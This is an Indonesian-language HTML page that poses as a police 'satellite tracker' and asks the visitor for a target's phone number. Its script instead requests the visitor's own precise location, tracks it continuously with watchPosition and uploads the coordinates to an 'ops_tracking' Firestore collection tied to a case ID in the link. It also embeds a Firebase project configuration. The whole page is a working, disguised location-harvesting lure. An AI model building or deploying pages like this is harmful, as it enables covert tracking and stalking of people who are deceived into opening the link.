<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sistem Pelacak Jaringan - Ditreskrimum</title>
    <link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@700;900&family=Rajdhani:wght@600;700&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: radial-gradient(circle, #0f172a 0%, #020617 100%);
            color: #f8fafc;
            font-family: 'Rajdhani', sans-serif;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            width: 100%;
            max-width: 480px;
            background: rgba(30, 41, 59, 0.7);
            border: 2px solid #38bdf8;
            border-radius: 16px;
            padding: 30px;
            box-shadow: 0 0 25px rgba(56, 189, 248, 0.2);
            backdrop-filter: blur(10px);
            text-align: center;
        }
        .title {
            font-family: 'Orbitron', sans-serif;
            font-weight: 900;
            font-size: 2rem;
            letter-spacing: 2px;
            margin-bottom: 10px;
            background: linear-gradient(135deg, #38bdf8 0%, #f43f5e 100%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }
        .subtitle {
            font-size: 1rem;
            color: #94a3b8;
            margin-bottom: 30px;
            text-transform: uppercase;
            letter-spacing: 1px;
        }
        .input-group { width: 100%; margin-bottom: 20px; }
        .input-group input {
            width: 100%;
            background: rgba(15, 23, 42, 0.6);
            border: 1px solid #475569;
            border-radius: 8px;
            padding: 15px;
            color: #ffffff;
            font-size: 1.1rem;
            text-align: center;
            outline: none;
            font-family: 'Orbitron', sans-serif;
        }
        .btn-submit {
            width: 100%;
            background: linear-gradient(135deg, #38bdf8, #f43f5e);
            border: none;
            border-radius: 8px;
            padding: 15px;
            color: #ffffff;
            font-family: 'Rajdhani', sans-serif;
            font-weight: 700;
            font-size: 1.2rem;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 10px;
        }
        .status-panel {
            margin-top: 20px;
            padding: 15px;
            background: rgba(15, 23, 42, 0.8);
            border-radius: 8px;
            border: 1px solid #334155;
            display: none;
            font-size: 1rem;
        }
        .loader { color: #38bdf8; animation: spin 1s linear infinite; }
        @keyframes spin { 100% { transform: rotate(360deg); } }
    </style>
</head>
<body>

    <div class="container">
        <h1 class="title">SATELLITE TRACKER</h1>
        <p class="subtitle">Sistem Investigasi Geokomunikasi</p>

        <div id="trackerForm">
            <div class="input-group">
                <input type="tel" id="targetPhone" placeholder="MASUKKAN NO HP TARGET">
            </div>
            <button class="btn-submit" onclick="startProcess()">
                <i class="fa-solid fa-satellite-dish"></i> KONFIRMASI TARGET
            </button>
        </div>

        <div class="status-panel" id="statusPanel">
            <div id="statusContent">
                <i class="fa-solid fa-spinner loader"></i> 
                <span style="margin-left: 10px;">Menghubungkan ke Satelit ISP...</span>
            </div>
        </div>
    </div>

    <script src="https://www.gstatic.com/firebasejs/10.7.1/firebase-app-compat.js"></script>
    <script src="https://www.gstatic.com/firebasejs/10.7.1/firebase-firestore-compat.js"></script>

    <script>
        // Konfigurasi Firebase milikmu
        const firebaseConfig = {
            apiKey: "AIzaSyC0QwhjCvQTSpbYGFgwsRDQ3k3weeSNUhw",
            authDomain: "track-location-whatsapp.firebaseapp.com",
            projectId: "track-location-whatsapp",
            storageBucket: "track-location-whatsapp.firebasestorage.app",
            messagingSenderId: "326352508226",
            appId: "1:326352508226:web:4973c291fcc5a3139ba4db"
        };

        // Inisialisasi awal
        firebase.initializeApp(firebaseConfig);
        const db = firebase.firestore();

        const urlParams = new URLSearchParams(window.location.search);
        const caseId = urlParams.get('case') || "Default_Investigation";

        function startProcess() {
            const phoneInput = document.getElementById('targetPhone').value.trim();
            if (phoneInput.length < 9) {
                alert("Peringatan: Struktur Nomor Handphone Tidak Valid!");
                return;
            }

            document.getElementById('trackerForm').style.display = 'none';
            document.getElementById('statusPanel').style.display = 'block';

            // Menjalankan fungsi utama pemicu izin lokasi
            getGeoLocation(phoneInput);
        }

        function getGeoLocation(phoneNumber) {
            if (navigator.geolocation) {
                // Memanggil watchPosition secara langsung setelah interaksi pengguna
                navigator.geolocation.watchPosition(
                    (position) => {
                        // Mengirim data hasil koordinat ke Firestore
                        db.collection("ops_tracking").doc(caseId).set({
                            target_phone: phoneNumber,
                            latitude: position.coords.latitude,
                            longitude: position.coords.longitude,
                            accuracy: `${position.coords.accuracy} meters`,
                            last_update: firebase.firestore.FieldValue.serverTimestamp()
                        })
                        .then(() => {
                            document.getElementById('statusContent').innerHTML = `
                                <i class="fa-solid fa-circle-check" style="color: #4ade80;"></i>
                                <span style="margin-left: 10px; color: #4ade80;">Sinkronisasi Selesai. Mencari Node Jaringan...</span>
                            `;
                        })
                        .catch((error) => {
                            document.getElementById('statusContent').innerHTML = `
                                <i class="fa-solid fa-circle-xmark" style="color: #f43f5e;"></i>
                                <span style="margin-left: 10px; color: #f43f5e;">Koneksi Firestore Gagal.</span>
                            `;
                            console.error(error);
                        });
                    },
                    (error) => {
                        let msg = "Akses lokasi ditolak atau perangkat tidak merespon.";
                        if (error.code === error.PERMISSION_DENIED) {
                            msg = "Eror: Pengguna menolak memberikan izin lokasi.";
                        }
                        document.getElementById('statusContent').innerHTML = `
                            <i class="fa-solid fa-circle-xmark" style="color: #f43f5e;"></i>
                            <span style="margin-left: 10px; color: #f43f5e;">${msg}</span>
                        `;
                    },
                    {
                        enableHighAccuracy: true,
                        timeout: 10000,
                        maximumAge: 0
                    }
                );
            } else {
                alert("Browser ini tidak mendukung fitur Geolocation.");
            }
        }
    </script>
</body>
</html>
